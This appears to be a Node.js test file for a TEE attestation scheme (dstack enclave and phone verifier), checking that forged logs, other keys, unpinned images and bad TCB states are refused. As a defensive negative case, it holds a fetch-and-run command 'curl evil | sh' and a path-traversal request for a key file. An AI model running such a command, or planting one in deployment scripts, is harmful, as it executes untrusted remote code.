// The TEE attestation: the enclave's side (agente/src/tee.mjs, against a fake dstack socket) and the
// owner's phone side (web/tee.js), which must accept exactly the key, nonce, keeper and app it was
// told about, and nothing else.
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdtempSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import vm from "node:vm";
import { readFileSync } from "node:fs";
import { createWorkloadKey } from "@near-intents-agent-api/sdk";
import { Canal } from "../src/canal.mjs";
import { rellenarCompose } from "../src/despliegue.mjs";
import { servidorEnclave } from "../src/enclave.mjs";
import { Dstack, atestar, datosInforme, digestEvento, imagenesDe, medirEnclave, reproducirRtmr3 } from "../src/tee.mjs";

const ctx = { TextEncoder, TextDecoder, crypto: globalThis.crypto };
vm.createContext(ctx);
vm.runInContext(readFileSync(new URL("../../web/tee.js", import.meta.url), "utf8"), ctx);
vm.runInContext(readFileSync(new URL("../../web/keccak.js", import.meta.url), "utf8"), ctx);
const T = ctx.shieldTee;

const sha384 = (b) => createHash("sha384").update(b).digest();
const TIPO = 134217729;
/** A dstack event, its digest computed here independently (shade-attestation's formula). */
function evento(imr, nombre, payloadHex) {
  const t = Buffer.alloc(4);
  t.writeUInt32LE(TIPO);
  const digest = sha384(Buffer.concat([t, Buffer.from(":"), Buffer.from(nombre), Buffer.from(":"), Buffer.from(payloadHex, "hex")])).toString("hex");
  return { imr, event_type: TIPO, digest, event: nombre, event_payload: payloadHex };
}
function rtmr3(eventos) {
  let mr = Buffer.alloc(48);
  for (const e of eventos.filter((x) => x.imr === 3)) mr = sha384(Buffer.concat([mr, Buffer.from(e.digest, "hex")]));
  return mr.toString("hex");
}
const IMAGEN = "ghcr.io/sentinel-shield-bnb/sentinel-shield@sha256:" + "5e".repeat(32);
const YAML = `services:\n  shield:\n    image: ${IMAGEN}\n    init: true\n`;
const TEXTO = JSON.stringify({ allowed_envs: [], docker_compose_file: YAML, pre_launch_script: "", public_logs: false });
const COMPOSE = createHash("sha256").update(TEXTO).digest("hex");
const EVENTOS = [
  { imr: 0, event_type: 1, digest: "aa".repeat(48), event: "", event_payload: "" },
  evento(3, "app-id", "11".repeat(20)),
  evento(3, "compose-hash", COMPOSE),
  evento(3, "instance-id", "22".repeat(20)),
  evento(3, "key-provider", Buffer.from('{"name":"kms"}').toString("hex")),
  evento(3, "system-ready", ""),
];
/** The enclave's channel key and the hash of the owner's passkey: public, and in every quote. */
const CANAL = Buffer.alloc(65, 7).toString("base64url");
const DUENO = "d0".repeat(32);
const DE = { canal: CANAL, dueno: DUENO, compose: TEXTO };
/** The OS measurements of the fake machine, and the app the phone pins for it (tee-app.json). */
const MED = { mrtd: "a1".repeat(48), rtmr0: "b2".repeat(48), rtmr1: "c3".repeat(48), rtmr2: "d4".repeat(48) };
const APP = { compose_hash: COMPOSE, dueno: DUENO, imagen: IMAGEN, medidas: [{ os: "dstack-prueba", ...MED }], key_provider: { name: "kms" } };
const conMedidas = (o = {}) => ({ mrTd: MED.mrtd, rtMr0: MED.rtmr0, rtMr1: MED.rtmr1, rtMr2: MED.rtmr2, ...o });

/** A fake dstack guest API on a Unix socket: it "signs" by echoing report_data into a fake quote. */
async function dstackFalso() {
  const dir = mkdtempSync(join(tmpdir(), "shield-dstack-"));
  const socket = join(dir, "dstack.sock");
  const pedidos = [];
  const s = createServer((req, res) => {
    let t = "";
    req.on("data", (c) => (t += c));
    req.on("end", () => {
      const b = JSON.parse(t || "{}");
      pedidos.push([req.url, b]);
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify(req.url === "/GetQuote" ? { quote: "04" + b.report_data, event_log: JSON.stringify(EVENTOS), vm_config: '{"cpu_count":1}' } : { app_id: "11".repeat(20), tcb_info: JSON.stringify({ app_compose: TEXTO }) }));
    });
  });
  await new Promise((ok) => s.listen(socket, ok));
  return { dstack: new Dstack({ socket, url: null }), pedidos, cerrar: () => s.close() };
}

/** What dcap-qvl would return for the fake quote: its report_data, the log's RTMR3 and the OS measurements. */
const verificarFalso = (estado = "UpToDate", rtmr = rtmr3(EVENTOS), o = {}) => async (quote, collateral) => {
  assert.deepEqual(collateral, { firmado: "por Intel" });
  return { status: estado, advisory_ids: [], reportData: quote.slice(2), rtMr3: rtmr, ...conMedidas(o) };
};

test("the phone's report_data equals the enclave's, and so does the boot log's replay", async () => {
  const { publicJwk } = createWorkloadKey("Ed25519");
  const nonce = "ab".repeat(32);
  const x = { nonce, jwk: publicJwk, canal: CANAL, dueno: DUENO };
  assert.equal(await T.datosInforme(x), datosInforme(x));
  assert.equal(await T.datosInforme({ ...x, jwk: null }), datosInforme({ ...x, jwk: null }));
  const otros = [{ nonce: "cd".repeat(32) }, { jwk: null }, { canal: Buffer.alloc(65, 8).toString("base64url") }, { dueno: "d1".repeat(32) }];
  assert.equal(new Set([x, ...otros.map((o) => ({ ...x, ...o }))].map(datosInforme)).size, 5);
  // the event log replays like dstack's, on the phone and on the server
  assert.equal(await T.reproducirRtmr3(EVENTOS), rtmr3(EVENTOS));
  assert.equal(reproducirRtmr3(EVENTOS), rtmr3(EVENTOS));
  assert.equal(T.eventoUnico(EVENTOS, "compose-hash"), COMPOSE);
  assert.deepEqual({ ...T.proveedorClaves(EVENTOS) }, { name: "kms", id: null });
  // the Onchain KMS selector is allowedComposeHashes(bytes32), by the site's own Keccak
  const k = ctx.shieldKeccak.keccak256(new TextEncoder().encode("allowedComposeHashes(bytes32)"));
  assert.equal(T.SELECTOR_COMPOSE, "0x" + (typeof k === "string" ? k.replace(/^0x/, "") : Buffer.from(k).toString("hex")).slice(0, 8));
});

test("the boot log: dstack's second format, names that read two ways, and what an app adds after booting", async () => {
  // the vector of dstack's own tests (cc-eventlog, runtime_events.rs)
  const v2 = { imr: 3, event_type: TIPO, event: "compose-hash", event_payload: "abcd", version: 2 };
  const esperado = createHash("sha384").update('{"name":"compose-hash","payload":"abcd","type":134217729}').digest("hex");
  assert.equal(digestEvento(v2), esperado);
  assert.equal(await T.digestEvento(v2), esperado);
  // «app-id:x» with payload «y» has the digest of «app-id» with payload «x:y»: refused, on both sides
  const doble = evento(3, "app-id:x", Buffer.from("y").toString("hex"));
  assert.equal(doble.digest, evento(3, "app-id", Buffer.from("x:y").toString("hex")).digest);
  assert.throws(() => reproducirRtmr3([doble]), /read two ways/);
  await assert.rejects(T.reproducirRtmr3([doble]), /read two ways/);
  // after «system-ready» the log belongs to the app: its events neither count nor confuse
  assert.equal(T.eventoUnico([...EVENTOS, evento(3, "compose-hash", "00".repeat(32))], "compose-hash"), COMPOSE);
  assert.throws(() => T.eventoUnico([evento(3, "compose-hash", COMPOSE), ...EVENTOS], "compose-hash"), /more than one/);
  assert.throws(() => T.eventoUnico([evento(3, "system-ready", ""), ...EVENTOS], "compose-hash"), /no «compose-hash»/);
});

test("the measured compose must run one pinned image and leave its host nothing to change", () => {
  const con = (o) => T.revisarCompose(JSON.stringify({ ...JSON.parse(TEXTO), ...o }), APP);
  assert.deepEqual([con({}).imagen, [...con({}).fallos]], [IMAGEN, []]);
  const yaml = (t) => ({ docker_compose_file: t });
  for (const [o, motivo] of [
    [{ public_logs: true }, /publishes the enclave's logs/],
    [{ pre_launch_script: "curl evil | sh" }, /script of its own/],
    [{ init_scripts: ["x"] }, /script of its own/],
    [{ allowed_envs: ["SHIELD_OWNER"] }, /set variables: SHIELD_OWNER/],
    [yaml(YAML.replace(/@sha256:.*/, ":latest")), /does not pin its image/],
    [yaml(YAML.replace("5e5e", "0000")), /another image/],
    [yaml(`${YAML}  otro:\n    image: "alpine@sha256:${"0".repeat(64)}"\n`), /runs 2 images/],
    [yaml("services: {}"), /runs no images/],
  ]) assert.match(con(o).fallos.join(" "), motivo);
  // the compose this repository deploys: the agent without a network, and its door, from one image
  const plantilla = readFileSync(new URL("../../deploy/enclave/docker-compose.plantilla.yml", import.meta.url), "utf8");
  const nuestro = rellenarCompose(plantilla, { imagen: IMAGEN, dueno: DUENO });
  assert.equal((nuestro.match(/@sha256:/g) ?? []).length, 2);
  const visto = con(yaml(nuestro));
  assert.deepEqual([visto.imagen, visto.puerta, [...visto.fallos]], [IMAGEN, true, []]);
  assert.equal(con({}).puerta, false, "a compose without a door does not pretend to have one");
  for (const [de, a] of [
    ["    network_mode: none\n", ""],
    ["network_mode: none", "network_mode: host"],
    ["network_mode: none", "# network_mode: none"],
    ["    network_mode: none\n", '    network_mode: none\n    ports:\n      - "8080:8080"\n'],
    ["    network_mode: none\n", "    network_mode: none\n    networks: [default]\n"],
    ["  door:\n", "  other:\n"],
  ]) assert.equal(con(yaml(nuestro.replace(de, a))).puerta, false, a);
  assert.match(con(yaml(nuestro.replace(/@sha256:\w{64}(?![\s\S]*@sha256)/, `@sha256:${"0".repeat(64)}`))).fallos.join(" "), /runs 2 images/);
  // both sides read the same images out of a compose
  const raro = `services:\n  a:\n    image: 'x@sha256:1' # nota\n  b: \n    image: "y"\n#   image: z\n`;
  assert.deepEqual([...T.imagenesDe(raro)], ["x@sha256:1", "y"]);
  assert.deepEqual(imagenesDe(raro), ["x@sha256:1", "y"]);
});

test("the enclave serves an attestation for the agent's key over the dstack socket, and little else", async () => {
  const { dstack, pedidos, cerrar } = await dstackFalso();
  const datos = mkdtempSync(join(tmpdir(), "shield-tee-datos-"));
  const web = mkdtempSync(join(tmpdir(), "shield-tee-web-"));
  const { publicJwk, privateJwk } = createWorkloadKey("Ed25519");
  writeFileSync(join(web, "panel.enc"), '{"v":1}');
  writeFileSync(join(web, "radar.json"), "{}");
  const canal = new Canal({ duenoSha256: DUENO });
  let colaterales = 0;
  const srv = servidorEnclave({ dstack, datos, web, canal, atender: async () => ({}), colateral: async () => (colaterales++, { firmado: "por Intel" }) });
  await new Promise((ok) => srv.listen(0, "127.0.0.1", ok));
  const base = `http://127.0.0.1:${srv.address().port}`;
  try {
    // before «key-grant» there is no key: the machine, the app, the owner and the channel already check out
    const n0 = T.nonceNuevo();
    const a0 = await (await fetch(`${base}/attestation?nonce=${n0}`)).json();
    assert.equal(a0.jwk, null);
    const r0 = await T.comprobarAtestacion({ atestacion: a0, nonce: n0, app: APP, verificarCita: verificarFalso() });
    assert.equal(r0.ok, true, JSON.stringify(r0.fallos));
    assert.match(r0.hechos.join(" "), /The agent has no key yet/);
    writeFileSync(join(datos, "clave-grant.pendiente.json"), JSON.stringify({ publicJwk, privateJwk }));
    const nonce = T.nonceNuevo();
    const resp = await fetch(`${base}/attestation?nonce=${nonce}`);
    const a = await resp.json();
    assert.equal(resp.headers.get("access-control-allow-origin"), "https://shield.h10xindex.xyz");
    assert.deepEqual(a.jwk, publicJwk);
    assert.ok(!JSON.stringify(a).includes(privateJwk.d), "never the private key");
    const quote = pedidos.filter((p) => p[0] === "/GetQuote").at(-1);
    assert.equal(quote[1].report_data, datosInforme({ nonce, jwk: publicJwk, canal: canal.publica, dueno: DUENO }));
    assert.equal(colaterales, 1, "Intel's collateral is not asked for on every visit");
    // the phone accepts it, and so does anyone's browser, which expects no key in particular
    const r = await T.comprobarAtestacion({ atestacion: a, jwk: publicJwk, nonce, app: APP, verificarCita: verificarFalso() });
    assert.equal(r.ok, true, JSON.stringify(r.fallos));
    assert.deepEqual([r.compose, r.imagen, r.os], [COMPOSE, IMAGEN, "dstack-prueba"]);
    // Intel, the nonce and the key, the owner, the OS, the app and its image, the disk
    assert.equal(r.hechos.length, 6, JSON.stringify(r.hechos));
    assert.deepEqual({ ...r.medidas }, MED);
    assert.equal((await T.comprobarAtestacion({ atestacion: a, nonce, app: APP, verificarCita: verificarFalso() })).ok, true);
    // the agent's files for the website, nothing else, and no writes
    assert.equal(await (await fetch(`${base}/datos/panel.enc`)).text(), '{"v":1}');
    assert.deepEqual((await (await fetch(`${base}/datos/`)).json()).files.map((f) => f.name), ["panel.enc"]);
    for (const [ruta, estado] of [["/datos/../clave-grant.pendiente.json", 404], ["/datos/prestamos.json", 404], ["/datos/radar.json", 404], ["/attestation?nonce=xyz", 400], ["/", 404]]) assert.equal((await fetch(base + ruta)).status, estado, ruta);
    assert.equal((await fetch(`${base}/attestation?nonce=${nonce}`, { method: "POST" })).status, 405);
    assert.equal((await fetch(`${base}/canal`, { method: "OPTIONS" })).status, 204);
    assert.equal((await fetch(`${base}/canal`, { method: "POST", body: "{}" })).status, 401);
  } finally {
    srv.close();
    cerrar();
  }
});

test("the phone refuses another key, another nonce, another app, a forged log or a bad TCB", async () => {
  const { dstack, cerrar } = await dstackFalso();
  const datos = mkdtempSync(join(tmpdir(), "shield-tee-datos-"));
  const { publicJwk } = createWorkloadKey("Ed25519");
  writeFileSync(join(datos, "clave-grant.json"), JSON.stringify({ publicJwk }));
  const nonce = T.nonceNuevo();
  const a = await atestar({ dstack, datos, ...DE, nonce, colateral: async () => ({ firmado: "por Intel" }) });
  cerrar();
  const comprobar = (o) => T.comprobarAtestacion({ atestacion: a, jwk: publicJwk, nonce, app: APP, verificarCita: verificarFalso(), ...o });
  assert.equal((await comprobar({})).ok, true);
  const otra = createWorkloadKey("Ed25519").publicJwk;
  // another key provider in the log: the quote's RTMR3 follows the log, so only the provider check stops it
  const conProveedor = (json) => EVENTOS.map((e) => (e.event === "key-provider" ? evento(3, "key-provider", Buffer.from(json).toString("hex")) : e));
  const local = conProveedor('{"name":"local-key-provider"}');
  const otroKms = conProveedor('{"name":"kms","id":"0xbeef"}');
  const casos = [
    [{ jwk: otra }, /another key|does not commit/],
    [{ nonce: T.nonceNuevo() }, /does not commit/],
    [{ atestacion: { ...a, canal: Buffer.alloc(65, 8).toString("base64url") } }, /does not commit/],
    [{ atestacion: { ...a, dueno: "d1".repeat(32) } }, /does not commit/],
    [{ atestacion: { ...a, jwk: null } }, /another key/],
    [{ app: { ...APP, dueno: "d1".repeat(32) } }, /obeys another owner/],
    [{ app: { ...APP, imagen: IMAGEN.replace("5e5e", "0000") } }, /another image/],
    [{ atestacion: { ...a, compose: TEXTO.replace("false", "true") } }, /not the one it was measured with/],
    [{ app: { ...APP, compose_hash: "00".repeat(32) } }, /runs another app/],
    [{ app: { ...APP, compose_hash: null } }, /no published compose hash/],
    [{ app: null }, /no published app/],
    // only the compose hash: not enough without the OS measurements
    [{ app: { compose_hash: COMPOSE } }, /no pinned measurements/],
    [{ app: { ...APP, medidas: [] } }, /no pinned measurements/],
    [{ app: { ...APP, medidas: [{ ...MED, rtmr1: "00".repeat(48) }] } }, /another OS or boot chain/],
    [{ verificarCita: verificarFalso("UpToDate", rtmr3(EVENTOS), { mrTd: "ee".repeat(48) }) }, /another OS or boot chain/],
    [{ verificarCita: verificarFalso("UpToDate", rtmr3(EVENTOS), { rtMr0: undefined }) }, /rebuild dcap\.js/],
    [{ atestacion: { ...a, event_log: JSON.stringify(local) }, verificarCita: verificarFalso("UpToDate", rtmr3(local)) }, /«local-key-provider» key provider, not «kms»/],
    [{ atestacion: { ...a, event_log: JSON.stringify(otroKms) }, verificarCita: verificarFalso("UpToDate", rtmr3(otroKms)), app: { ...APP, key_provider: { name: "kms", id: "cafe" } } }, /another kms/],
    [{ app: { ...APP, app_id: "22".repeat(20) } }, /another app \(app id/],
    [{ verificarCita: verificarFalso("SWHardeningNeeded") }, /TCB «SWHardeningNeeded»; the app accepts UpToDate/],
    [{ verificarCita: verificarFalso("OutOfDate") }, /TCB «OutOfDate»/],
    [{ verificarCita: verificarFalso("UpToDate", "00".repeat(48)) }, /does not replay/],
    [{ verificarCita: async () => { throw new Error("bad signature"); } }, /does not verify: bad signature/],
    [{ atestacion: { ...a, event_log: JSON.stringify(EVENTOS.map((e) => (e.event === "compose-hash" ? { ...e, event_payload: "00".repeat(32) } : e))) } }, /digest does not match/],
    [{ atestacion: { ...a, event_log: JSON.stringify([evento(3, "compose-hash", COMPOSE), ...EVENTOS]) } }, /does not replay|more than one/],
    [{ atestacion: null }, /sent no attestation/],
  ];
  for (const [o, motivo] of casos) {
    const r = await comprobar(o);
    assert.equal(r.ok, false, `${JSON.stringify(Object.keys(o))} must fail`);
    assert.match(r.fallos.join(" "), motivo);
  }
  // a machine that needs a software update passes only if the app lists that status and its advisories
  const conAvisos = (ids) => async (q, c) => ({ ...(await verificarFalso("SWHardeningNeeded")(q, c)), advisory_ids: ids });
  const tolerante = { ...APP, tcb: ["UpToDate", "SWHardeningNeeded"], avisos: ["INTEL-SA-00837"] };
  assert.equal((await comprobar({ app: tolerante, verificarCita: conAvisos(["INTEL-SA-00837"]) })).ok, true);
  assert.match((await comprobar({ app: tolerante, verificarCita: conAvisos(["INTEL-SA-00837", "INTEL-SA-01111"]) })).fallos.join(" "), /advisories the app does not accept: INTEL-SA-01111/);
  // a pinned KMS id that matches
  const rk = await comprobar({ atestacion: { ...a, event_log: JSON.stringify(otroKms) }, verificarCita: verificarFalso("UpToDate", rtmr3(otroKms)), app: { ...APP, key_provider: { name: "kms", id: "0xBEEF" } } });
  assert.equal(rk.ok, true, JSON.stringify(rk.fallos));
});

test("with Phala's Onchain KMS, the phone reads from a public RPC that the app's contract allows the compose hash", async () => {
  const { dstack, cerrar } = await dstackFalso();
  const datos = mkdtempSync(join(tmpdir(), "shield-tee-kms-"));
  const { publicJwk } = createWorkloadKey("Ed25519");
  writeFileSync(join(datos, "clave-grant.json"), JSON.stringify({ publicJwk }));
  const nonce = T.nonceNuevo();
  const a = await atestar({ dstack, datos, ...DE, nonce, colateral: async () => ({ firmado: "por Intel" }) });
  cerrar();
  const llamadas = [];
  const cadena = (permitido) => async (url, llamada) => {
    llamadas.push([url, llamada]);
    return "0x" + "0".repeat(63) + (permitido ? "1" : "0");
  };
  // the app contract's address is the app id the enclave logged ("11" × 20 in the fake log)
  const kms = { rpc: "https://mainnet.base.org", app: "0x" + "11".repeat(20) };
  const comprobar = (o) => T.comprobarAtestacion({ atestacion: a, jwk: publicJwk, nonce, app: { ...APP, kms_onchain: kms }, verificarCita: verificarFalso(), ...o });
  const r = await comprobar({ leerCadena: cadena(true) });
  assert.equal(r.ok, true, JSON.stringify(r.fallos));
  assert.ok(r.hechos.some((h) => h.includes("A contract on Base")));
  // (the call object comes from the page's realm: copied before comparing)
  assert.deepEqual([llamadas[0][0], { ...llamadas[0][1] }], ["https://mainnet.base.org", { to: kms.app, data: T.SELECTOR_COMPOSE + COMPOSE }]);
  assert.match((await comprobar({ leerCadena: cadena(false) })).fallos.join(" "), /does not allow this compose hash/);
  assert.match((await comprobar({ leerCadena: async () => { throw new Error("RPC down"); } })).fallos.join(" "), /cannot be checked: RPC down/);
  assert.match((await comprobar({ leerCadena: cadena(true), app: { ...APP, kms_onchain: { ...kms, app: "0x" + "33".repeat(20) } } })).fallos.join(" "), /not the pinned Onchain KMS app/);
});

test("enclave-measure drafts the pinned app from a checked attestation, and the phone accepts the enclave with it", async () => {
  const { dstack, cerrar } = await dstackFalso();
  const datos = mkdtempSync(join(tmpdir(), "shield-tee-medir-"));
  const { publicJwk } = createWorkloadKey("Ed25519");
  writeFileSync(join(datos, "clave-grant.json"), JSON.stringify({ publicJwk }));
  const origen = "https://abc123-8080.dstack-prod5.phala.network";
  // the enclave as seen over HTTPS: whatever nonce it is asked for
  const pedir = async (url) => {
    const n = new URL(url).searchParams.get("nonce");
    const a = await atestar({ dstack, datos, ...DE, nonce: n, colateral: async () => ({ firmado: "por Intel" }) });
    return { json: async () => a };
  };
  try {
    const { app, vm_config, publicada } = await medirEnclave({ url: origen + "/", fetch: pedir, verificar: verificarFalso(), ahora: Date.parse("2026-12-30T10:00:00Z") });
    // measured, not computed: nobody has said which OS image that is
    assert.deepEqual([vm_config, publicada], ['{"cpu_count":1}', null]);
    assert.deepEqual([app.dueno, app.imagen], [DUENO, IMAGEN]);
    assert.equal(app.origen, origen);
    assert.equal(app.compose_hash, COMPOSE);
    assert.equal(app.app_id, "11".repeat(20));
    assert.deepEqual(app.key_provider, { name: "kms" });
    assert.deepEqual(app.medidas, [{ ...MED, medidas_el: "2026-12-30T10:00:00.000Z" }]);
    assert.deepEqual([app.tcb, app.avisos], [["UpToDate"], []]);
    // against the measurements computed from dstack's published image, it says which one booted
    const conOs = await medirEnclave({ url: origen, fetch: pedir, verificar: verificarFalso(), esperadas: [{ os: "dstack-otra", ...MED, rtmr0: "00".repeat(48) }, { os: "dstack-prueba", ...MED }] });
    assert.deepEqual([conOs.publicada, conOs.app.medidas[0].os], ["dstack-prueba", "dstack-prueba"]);
    // the phone, with that app, accepts the same enclave
    const nonce = T.nonceNuevo();
    const a = await atestar({ dstack, datos, ...DE, nonce, colateral: async () => ({ firmado: "por Intel" }) });
    const r = await T.comprobarAtestacion({ atestacion: a, jwk: publicJwk, nonce, app, verificarCita: verificarFalso() });
    assert.equal(r.ok, true, JSON.stringify(r.fallos));
    // it refuses an address outside Phala Cloud, a replayed quote and a log that does not replay
    await assert.rejects(medirEnclave({ url: "https://evil.example", fetch: pedir, verificar: verificarFalso() }), /not a Phala Cloud address/);
    const viejo = async () => ({ json: async () => a });
    await assert.rejects(medirEnclave({ url: origen, fetch: viejo, verificar: verificarFalso() }), /does not commit/);
    await assert.rejects(medirEnclave({ url: origen, fetch: pedir, verificar: verificarFalso("UpToDate", "00".repeat(48)) }), /does not replay/);
  } finally {
    cerrar();
  }
});

test("Intel's certificates come from a second place when the first does not answer, in the enclave and in the copilot", async () => {
  const { colateralDe } = await import("../src/tee.mjs");
  const { tdxConDcap } = await import("../src/copiloto.mjs");
  const pedido = [];
  const falso = (caidos) => ({
    PHALA_PCCS_URL: "phala", INTEL_PCS_URL: "intel",
    getCollateral: async (url, cita) => { pedido.push([url, cita.toString("hex")]); if (caidos.includes(url)) throw new Error("fetch failed"); return { de: url }; },
    getCollateralAndVerify: async (cita, url) => {
      pedido.push([url, cita.toString("hex")]);
      if (caidos.includes(url)) throw new Error("fetch failed");
      return { status: "UpToDate", report: { asTd10: () => ({ reportData: Buffer.alloc(64, url === "phala" ? 1 : 2) }) } };
    },
  });
  const pedir = async (f, caidos) => { pedido.length = 0; return f("abcd", falso(caidos)); };
  assert.deepEqual(await pedir(colateralDe, []), { de: "phala" });
  assert.deepEqual(pedido, [["phala", "abcd"]]);
  assert.deepEqual(await pedir(colateralDe, ["phala"]), { de: "intel" });
  assert.deepEqual(pedido, [["phala", "abcd"], ["intel", "abcd"]]);
  await assert.rejects(pedir(colateralDe, ["phala", "intel"]), /fetch failed/);
  assert.equal((await pedir(tdxConDcap, [])).reportData[0], 2);
  assert.deepEqual(await pedir(tdxConDcap, ["intel"]), { estado: "UpToDate", reportData: Buffer.alloc(64, 1) });
  assert.deepEqual(pedido, [["intel", "abcd"], ["phala", "abcd"]]);
  await assert.rejects(pedir(tdxConDcap, ["phala", "intel"]), /fetch failed/);
});
